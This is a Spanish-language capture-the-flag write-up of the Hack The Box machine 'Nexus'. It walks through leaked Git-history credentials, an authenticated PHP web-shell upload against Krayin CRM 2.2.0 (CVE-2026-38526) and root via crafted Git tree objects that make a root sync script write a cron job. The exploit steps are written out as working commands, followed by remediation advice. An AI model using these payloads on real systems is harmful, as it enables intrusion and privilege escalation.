---
Estado: Completada
Plataforma: HackTheBox
SO: Linux (Ubuntu)
Dificultad: Fácil
VectorInicial: Credenciales filtradas en el historial de un repositorio Gitea y RCE en Krayin CRM
ServicioInicial: Nginx, Gitea y Krayin CRM
PuertoInicial: 80
Credenciales: j.matthew@nexus.htb / N27xh!!2ucY04; jones / y27xb3ha!!74GbR
Usuarios: www-data, jones, root
Privesc: Directory traversal en el sincronizador de plantillas de Gitea ejecutado como root
Tecnicas:
  - Enumeración de vhosts
  - análisis de historial Git
  - subida arbitraria de PHP
  - reutilización de credenciales
  - objetos Git manipulados
  - systemd timer
Herramientas: gomap 2.5.0, ffuf, curl, Git, Python, Paramiko, SSH
Fecha: 2026-10-15
---
<img width="335" alt="Nexus" src="img/nexus.png" />

# Nexus — Hack The Box

| Dato | Valor |
| --- | --- |
| Sistema | Linux (Ubuntu) |
| Dificultad | Fácil |
| IP asignada | `10.129.171.3` |
| Dominio principal | `nexus.htb` |
| Subdominios | `git.nexus.htb`, `billing.nexus.htb` |
| Aplicación | Krayin CRM 2.2.0 |
| CVE de acceso inicial | [CVE-2026-38526](https://www.cve.org/CVERecord?id=CVE-2026-38526) |

## Respuestas de las preguntas

| # | Pregunta | Respuesta |
| ---: | --- | --- |
| 1 | ¿Cuántos puertos TCP están abiertos? | **2**: 22 y 80 |
| 2 | ¿Cuál es el correo completo de la persona responsable de contratación? | **`j.matthew@nexus.htb`** |
| 3 | ¿Qué subdominio adicional aloja el servicio Git? | **`git.nexus.htb`** |
| 4 | ¿Qué valor tiene `DB_PASSWORD` en el repositorio expuesto? | **`N27xh!!2ucY04`** |
| 5 | ¿Qué versión de Krayin CRM se ejecuta en `billing`? | **2.2.0** |
| 6 | ¿Qué CVE permite la subida de PHP sin restricciones y la ejecución remota? | **CVE-2026-38526** |
| 7 | ¿Cuál es la contraseña de `jones`? | **`y27xb3ha!!74GbR`** |
| 8 | ¿Cuál es la flag del directorio personal de `jones`? | `[flag omitida]` |
| 9 | ¿Qué unidad activa la sincronización de plantillas? | **`gitea-template-sync.service`** |
| 10 | ¿Cuál es la flag del directorio personal de root? | `[flag omitida]` |

La pregunta 9 está redactada como una pregunta sobre el timer, pero HTB espera como respuesta el nombre de la unidad que este activa: `gitea-template-sync.service`. El timer en sí se llama `gitea-template-sync.timer` y dispara el servicio cada minuto.

## Flags

| Flag | Valor |
| --- | --- |
| Usuario (`/home/jones/user.txt`) | `[flag omitida]` |
| Root (`/root/root.txt`) | `[flag omitida]` |

## Resumen de la ruta

`gomap` encuentra SSH y HTTP → el vhost `git` lleva a Gitea y expone un repositorio de despliegue → el historial conserva una contraseña borrada del `.env` actual → la contraseña permite acceder al CRM en `billing.nexus.htb` → Krayin 2.2.0 acepta una carga PHP por el endpoint TinyMCE y da ejecución como `www-data` → el `.env` activo contiene otra contraseña reutilizada por SSH y Gitea para `jones` → una tarea root sincroniza plantillas de Gitea sin normalizar las rutas de sus árboles Git → un nombre de ruta con `..` escribe una tarea de cron como root y permite leer la flag final.

## Enumeración con GoMap

Empezamos con GoMap, como acordamos para comparar su comportamiento con la máquina anterior. En este entorno estaba instalada la versión **2.5.0**, commit `c95e0cde3761463382192546b833ae44f3f17d01`, compilada el 7 de octubre de 2026. Guardamos el resultado completo en JSON para conservar los diagnósticos y la evidencia de identificación:

```bash
gomap -v
gomap -s -p - --format json --out /tmp/nexus-gomap.json 10.129.171.3
```

GoMap informó de **2 puertos abiertos**. La salida JSON incluyó:

```text
22/tcp open  ssh   SSH-2.0 - OpenSSH 9.6p1 Ubuntu-3ubuntu13.16
80/tcp open  http  Nginx 1.24.0

confidence: high
evidence: protocol banner
detection_path: banner-parser
```

Para revisar esos campos de forma compacta podemos consultar el JSON con `jq`:

```bash
jq -r '.hosts[] | .results[] |
  "\(.port)/tcp open \(.service) \(.version) confidence=\(.confidence) evidence=\(.evidence)"' \
  /tmp/nexus-gomap.json
```

La ejecución tardó `28174 ms` (unos 28 segundos) al revisar los 65.535 puertos TCP. De ellos, 64.797 rechazaron la conexión y 736 terminaron como no concluyentes por timeout. GoMap lo dejó explícito:

```text
TCP discovery inconclusive on 10.129.171.3: 736 unresolved ports (timeout=736);
these are not confirmed closed.
```

En esta ejecución encontró correctamente los dos servicios expuestos y separó los timeouts de los puertos que rechazaron la conexión. Conservamos el JSON porque permite volver a revisar la latencia, la confianza y la evidencia si aparece una discrepancia.

## Vhosts y correo de la responsable de contratación

Al consultar la IP por HTTP, Nginx nos redirige al host `nexus.htb`. Podemos seguir esa redirección indicando el vhost en cada petición, sin modificar la resolución DNS local:

```bash
curl -i http://10.129.171.3/
curl -sS --resolve nexus.htb:80:10.129.171.3 http://nexus.htb/ -o /tmp/nexus-home.html
```

La primera petición devolvió `302 Moved Temporarily` con `Location: http://nexus.htb/`. La página es el sitio de Nexus Energy Authority e incluye una oferta de trabajo. Al inspeccionar el HTML —y abrir el modal de la oferta— encontramos el contacto de la persona responsable de contratación:

```html
<a href="mailto:j.matthew@nexus.htb">j.matthew@nexus.htb</a>
```

Por tanto, la respuesta completa es **`j.matthew@nexus.htb`**.

También buscamos hosts virtuales con FFUF. Además de `git`, la búsqueda encontró `billing`, que nos lleva al CRM:

```bash
ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt:FUZZ \
  -u http://10.129.171.3/ -H 'Host: FUZZ.nexus.htb' \
  -mc all -fc 301 -fs 154 -t 50 -rate 80 -s
```

```text
git
billing
```

El filtro de tamaño se eligió después de comparar la respuesta por defecto del vhost, para que las respuestas genéricas no ocultaran los resultados interesantes. `git.nexus.htb` muestra la página de Gitea; `billing.nexus.htb` redirige a `/admin/login`.

## Credenciales filtradas en el historial de Gitea

La página de repositorios públicos de Gitea (`/explore/repos`) muestra `admin/krayin-docker-setup`. Lo clonamos y revisamos su historial, no solo el estado actual del repositorio:

```bash
git -c http.curloptResolve=git.nexus.htb:80:10.129.171.3 \
  clone http://git.nexus.htb/admin/krayin-docker-setup.git
cd krayin-docker-setup
git log --oneline --all
```

La salida muestra dos commits:

```text
9b817fa Upload files to "/"
1615c46 Upload files to "/"
```

En el commit inicial, `.env` contiene una contraseña. El segundo commit cambia `APP_URL` y deja vacío `DB_PASSWORD`, pero la modificación no borra el secreto del commit anterior:

```bash
git show 1615c46:.env | grep '^DB_PASSWORD='
git show 9b817fa:.env | grep '^DB_PASSWORD='
```

```text
DB_PASSWORD=N27xh!!2ucY04
DB_PASSWORD=
```

La respuesta a la pregunta 4 es el valor histórico **`N27xh!!2ucY04`**. La descripción pública de la máquina anticipa que las credenciales filtradas sirven para entrar a Krayin. El login acepta `j.matthew@nexus.htb` junto con esa contraseña y devuelve una redirección a `/admin/dashboard`.

## Acceso inicial: RCE en Krayin CRM

Al abrir `billing.nexus.htb/admin/login`, la página de autenticación muestra el pie de versión **2.2.0**. Esa versión es vulnerable a **CVE-2026-38526**, una subida autenticada de archivos PHP mediante `/admin/tinymce/upload`. Para esta máquina, la secuencia es: iniciar sesión, conservar la cookie de sesión y el token CSRF, subir el PHP con el campo `file` y pedir la URL devuelta por el servidor.

Creamos una shell web pequeña que ejecuta el comando indicado por el parámetro `cmd`:

```bash
cat > /tmp/nexus-rce.php <<'PHP'
<?php
header('Content-Type: text/plain');
$cmd = $_GET['cmd'] ?? 'id';
echo shell_exec($cmd . ' 2>&1');
?>
PHP
```

Primero obtenemos un token CSRF del formulario de login y enviamos las credenciales filtradas. El servidor confirma la autenticación con una redirección al dashboard:

```bash
curl -sS --resolve billing.nexus.htb:80:10.129.171.3 \
  -c /tmp/nexus-cj http://billing.nexus.htb/admin/login -o /tmp/login.html
TOKEN=$(python3 -c 'from bs4 import BeautifulSoup; print(BeautifulSoup(open("/tmp/login.html").read(), "html.parser").select_one("input[name=_token]")["value"])')
curl -sS --resolve billing.nexus.htb:80:10.129.171.3 \
  -b /tmp/nexus-cj -c /tmp/nexus-cj -D /tmp/login-response.h -o /dev/null \
  -X POST http://billing.nexus.htb/admin/login \
  --data-urlencode "_token=$TOKEN" \
  --data-urlencode 'email=j.matthew@nexus.htb' \
  --data-urlencode 'password=N27xh!!2ucY04'
head -n 8 /tmp/login-response.h
```

```text
HTTP/1.1 302 Found
Location: http://billing.nexus.htb/admin/dashboard
```

Una vez dentro, cargamos el dashboard para obtener el token CSRF vigente de la sesión y enviamos la shell web:

```bash
curl -sS --resolve billing.nexus.htb:80:10.129.171.3 \
  -b /tmp/nexus-cj -c /tmp/nexus-cj \
  http://billing.nexus.htb/admin/dashboard -o /tmp/dashboard.html
TOKEN=$(python3 -c 'from bs4 import BeautifulSoup; print(BeautifulSoup(open("/tmp/dashboard.html").read(), "html.parser").select_one("input[name=_token]")["value"])')

curl -sS --resolve billing.nexus.htb:80:10.129.171.3 \
  -b /tmp/nexus-cj -c /tmp/nexus-cj \
  -H "X-CSRF-TOKEN: $TOKEN" \
  -F 'file=@/tmp/nexus-rce.php;filename=probe.php;type=image/jpeg' \
  http://billing.nexus.htb/admin/tinymce/upload
```

El endpoint devolvió HTTP 200 y una ruta bajo `storage/tinymce`:

```json
{"location":"http://billing.nexus.htb/storage/tinymce/283349abbea23df62b2881c6f9fa0192.php"}
```

Al solicitar esa ruta con `cmd=id` confirmamos ejecución de comandos como el usuario de PHP:

```bash
curl -sS --resolve billing.nexus.htb:80:10.129.171.3 \
  'http://billing.nexus.htb/storage/tinymce/283349abbea23df62b2881c6f9fa0192.php?cmd=id'
```

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

La vulnerabilidad está en la falta de validación estricta del tipo y extensión del archivo y en su almacenamiento dentro de una ruta que PHP puede ejecutar. Como contramedida, el CRM debe rechazar extensiones ejecutables, validar el contenido con una lista permitida y guardar los archivos fuera del webroot.

## De `www-data` a `jones`

Con ejecución como `www-data`, revisamos la configuración activa de la aplicación:

```bash
cat /var/www/krayin/.env
```

La contraseña de base de datos configurada en la instalación real es distinta de la que quedó expuesta en el historial Git:

```text
DB_USERNAME=krayin
DB_PASSWORD=y27xb3ha!!74GbR
```

La enumeración de cuentas mostró al usuario local `jones` y al usuario de sistema `git`. Probamos la contraseña encontrada en el `.env` activo en SSH; la reutilización funcionó:

```bash
ssh jones@10.129.171.3
id
cat /home/jones/user.txt
```

```text
uid=1000(jones) gid=1000(jones) groups=1000(jones),100(users)
[flag omitida]
```

Esta contraseña también permitió autenticarnos contra la API de Gitea como `jones`. La respuesta de `/api/v1/user` confirmó que su correo es `j.matthew@nexus.htb`, enlazando la identidad de la oferta de trabajo con la cuenta del sistema.

## Enumeración de Gitea y del servicio systemd

Desde SSH revisamos los sockets locales. Gitea escucha en `127.0.0.1:3000`, aunque el proxy web ya nos permite llegar desde el vhost `git`:

```bash
ss -lntup
```

```text
tcp LISTEN ... 127.0.0.1:3306   ...   # MySQL
tcp LISTEN ... 127.0.0.1:3000   ...   # Gitea
tcp LISTEN ... 0.0.0.0:22       ...   # SSH
tcp LISTEN ... 0.0.0.0:80       ...   # Nginx
```

La lista de timers incluye una tarea específica para sincronizar plantillas. La pregunta 9 de HTB pide como respuesta el nombre del **servicio activado**:

```bash
systemctl list-timers --all --no-pager
```

```text
UNIT                       ACTIVATES
gitea-template-sync.timer  gitea-template-sync.service
```

Por eso la respuesta aceptada por HTB es **`gitea-template-sync.service`**. El nombre del timer que aparece en `UNIT` es `gitea-template-sync.timer`; su archivo establece una ejecución al arranque y otra cada minuto.

El servicio se ejecuta como root y llama a un script de Python:

```bash
systemctl cat gitea-template-sync.timer
systemctl cat gitea-template-sync.service
```

```ini
# gitea-template-sync.timer
[Timer]
OnBootSec=1min
OnUnitActiveSec=1min
Unit=gitea-template-sync.service

# gitea-template-sync.service
[Service]
Type=oneshot
User=root
ExecStart=/usr/bin/python3 /etc/gitea/template-sync.py
TimeoutStartSec=50s
```

El script consulta la API de Gitea y procesa cada repositorio marcado como plantilla. Para cada archivo del árbol Git, construye una ruta bajo `/home/git/template-staging/<owner>/<repo>` y copia el contenido. El problema es que une el nombre de ruta controlado por el repositorio con la ruta de staging sin comprobar que el resultado siga dentro de ese directorio:

```python
stage_path = os.path.join(STAGING_DIR, owner, name)
target = os.path.join(stage_path, filepath)
target_dir = os.path.dirname(target)
os.makedirs(target_dir, exist_ok=True)
with open(target, 'wb') as f:
    f.write(cat_result.stdout)
```

Una ruta con varios componentes `..` escapa del directorio de staging. Como el sincronizador corre con UID 0, puede escribir archivos fuera de la carpeta prevista.

## Escalada a root mediante un árbol Git manipulado

Con la cuenta `jones` creamos por API un repositorio público marcado como plantilla. El endpoint `/user/repos` aceptó la opción `template: true`:

```bash
curl --resolve git.nexus.htb:80:10.129.171.3 \
  -u 'jones:<CONTRASEÑA_DE_JONES>' \
  -H 'Content-Type: application/json' \
  -d '{"name":"nexus-sync-poc","private":false,"template":true,"auto_init":true}' \
  http://git.nexus.htb/api/v1/user/repos
```

La respuesta fue `201 Created` y confirmó `"full_name":"jones/nexus-sync-poc"` y `"template":true`. Un cliente Git normal no permite crear rutas que contengan `..` en el árbol de trabajo, así que construimos directamente los objetos Git de bajo nivel: un blob con la tarea cron, los árboles de `etc/cron.d` y cinco árboles llamados `..`, y un commit que apunta al árbol final.

```bash
git -c http.curloptResolve=git.nexus.htb:80:10.129.171.3 \
  clone http://git.nexus.htb/jones/nexus-sync-poc.git
cd nexus-sync-poc

blob=$(printf '%s\n' \
  '* * * * * root /bin/cp /root/root.txt /tmp/nexus-root.txt && /bin/chmod 644 /tmp/nexus-root.txt' \
  | git hash-object -w --stdin)

tree=$(printf '100644 blob %s\tnexus-root\n' "$blob" | git mktree --missing)
tree=$(printf '040000 tree %s\tcron.d\n' "$tree" | git mktree --missing)
tree=$(printf '040000 tree %s\tetc\n' "$tree" | git mktree --missing)

for _ in 1 2 3 4 5; do
  tree=$(printf '040000 tree %s\t..\n' "$tree" | git mktree --missing)
done

commit=$(printf 'crafted template path\n' | \
  git -c user.name=HTB -c user.email=htb@localhost commit-tree "$tree")
git update-ref refs/heads/main "$commit"
git -c http.curloptResolve=git.nexus.htb:80:10.129.171.3 \
  push --force origin HEAD:refs/heads/main
```

Cuando Git solicite credenciales para el `push`, usamos `jones` / `y27xb3ha!!74GbR`.

El árbol entregó al sincronizador esta ruta:

```text
../../../../../etc/cron.d/nexus-root
```

La ruta asciende desde `/home/git/template-staging/jones/nexus-sync-poc` hasta `/` y luego apunta a `/etc/cron.d/nexus-root`. El log del servicio confirmó la copia fuera del staging:

```text
[2026-10-15 08:49:30] Template sync starting
[2026-10-15 08:49:31] Found 1 template repo(s)
[2026-10-15 08:49:31] Syncing template: jones/nexus-sync-poc
[2026-10-15 08:49:31]   synced: ../../../../../etc/cron.d/nexus-root
[2026-10-15 08:49:31] Template sync complete
```

La tarea cron copió `/root/root.txt` a `/tmp/nexus-root.txt` y lo hizo legible. En el siguiente minuto comprobamos el propietario y el contenido:

```bash
ls -l /tmp/nexus-root.txt
cat /tmp/nexus-root.txt
```

```text
-rw-r--r-- 1 root root 33 Oct 15 08:50 /tmp/nexus-root.txt
[flag omitida]
```

El archivo pertenece a root y contiene la flag solicitada.

## Medidas correctivas

- No conservar secretos en el historial Git: rotar credenciales filtradas y eliminar los secretos del historial mediante una reescritura controlada.
- No reutilizar la contraseña de base de datos en CRM, SSH ni Gitea; usar credenciales distintas y con privilegios mínimos.
- Validar estrictamente las cargas de TinyMCE y almacenarlas fuera del directorio ejecutable por PHP.
- Al escribir archivos desde repositorios, canonicalizar la ruta resultante y comprobar que permanece dentro de staging; rechazar componentes `..` y rutas absolutas.
- No ejecutar como root un sincronizador que procesa datos controlados por usuarios. Ejecutarlo con una cuenta aislada y permisos mínimos, y proteger cualquier destino privilegiado.
- Revisar periódicamente tokens de API y limitar los repositorios que puede consultar el proceso de sincronización.

## Conclusión

Nexus conecta tres fallos que por separado parecen pequeños: una contraseña que se borró del archivo pero no del historial, una subida PHP sin validación en el CRM y un sincronizador de plantillas que confía en rutas procedentes de Git. La primera brecha abre el panel; el `.env` activo permite pasar a `jones`; y la revisión del timer y su código muestra cómo cruzar el límite de privilegios hasta root. La escalada resulta especialmente instructiva porque el traversal no se introduce con un archivo normal del árbol de trabajo: hay que construir objetos Git directamente para que `git ls-tree` entregue los componentes `..` al script.

## Valoración para Hack The Box

| Matriz | Puntuación | Motivo |
| --- | ---: | --- |
| Realismo | **8/10** | Las credenciales olvidadas en Git, la reutilización de contraseñas y un job privilegiado que confía en contenido externo son fallos plausibles. La cadena concreta de árboles Git manipulados está deliberadamente preparada para el laboratorio. |
| CVE | **8/10** | CVE-2026-38526 proporciona un acceso inicial claro y relevante, aunque la escalada final depende de un fallo lógico en un script propio, no de una segunda CVE. |
| Enumeración | **9/10** | Hay que revisar vhosts, el historial completo del repositorio, el `.env` activo, servicios locales, timers y el código del sincronizador antes de elegir el payload de escalada. |

- **Review:** ★★★★☆ (4/5)
- **Cabecera:** De un secreto olvidado en Git a una plantilla como root
- **Texto:** Nexus enlaza muy bien la enumeración web con la escalada local: el historial del repositorio abre el CRM, su configuración conduce a SSH y el código del sincronizador explica el salto final. La parte de los árboles Git manipulados exige entender qué datos consume el proceso root, y hace que la escalada sea memorable sin volver confusa la ruta.

La instancia HTB es efímera y no requiere limpieza al detenerla.
